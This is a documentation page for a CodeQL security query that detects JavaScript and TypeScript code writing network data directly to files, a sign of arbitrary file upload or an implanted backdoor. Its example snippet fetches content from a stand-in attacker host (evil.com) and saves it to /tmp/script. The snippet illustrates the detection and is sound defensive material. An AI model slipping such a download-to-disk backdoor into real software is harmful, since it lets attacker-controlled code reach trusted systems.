---
id: "codeql-js-http-to-file-access"
title: "Network data written to file (JavaScript and TypeScript)"
aliases:
  - "js/http-to-file-access"
  - "CWE-912"
  - "CWE-434"
codeql:
  id: "js/http-to-file-access"
  language: "javascript"
  kind: "path-problem"
  severity: "warning"
  securitySeverity: 6.3
  precision: "medium"
  cwes:
    - "CWE-912"
    - "CWE-434"
---

# Network data written to file

Writing network data directly to the file system allows arbitrary file upload and might indicate a backdoor.

| Field | Value |
| --- | --- |
| Query | `js/http-to-file-access` |
| Language | JavaScript and TypeScript |
| Kind | path-problem |
| Severity | warning |
| Security severity (CVSS-style) | 6.3 |
| Precision | medium |
| Weaknesses | [CWE-912](https://cwe.mitre.org/data/definitions/912.html), [CWE-434](https://cwe.mitre.org/data/definitions/434.html) |
| Tags | `security` |

## Overview

Storing user-controlled data on the local file system without further validation allows arbitrary file upload, and may be an indication of malicious backdoor code that has been implanted into an otherwise trusted code base.

## Recommendation

Examine the highlighted code closely to ensure that it is behaving as intended.

## Example

The following example shows backdoor code that downloads data from the URL `https://evil.com/script`, and stores it in the local file `/tmp/script`.

```javascript
var https = require("https");
var fs = require("fs");

https.get('https://evil.com/script', res => {
  res.on("data", d => {
    fs.writeFileSync("/tmp/script", d)
  })
});
```

Other parts of the program might then assume that since `/tmp/script` is a local file its contents can be trusted, while in fact they are obtained from an untrusted remote source.

## References

- OWASP: [Trojan Horse](https://www.owasp.org/index.php/Trojan_Horse).
- OWASP: [Unrestricted File Upload](https://www.owasp.org/index.php/Unrestricted_File_Upload).
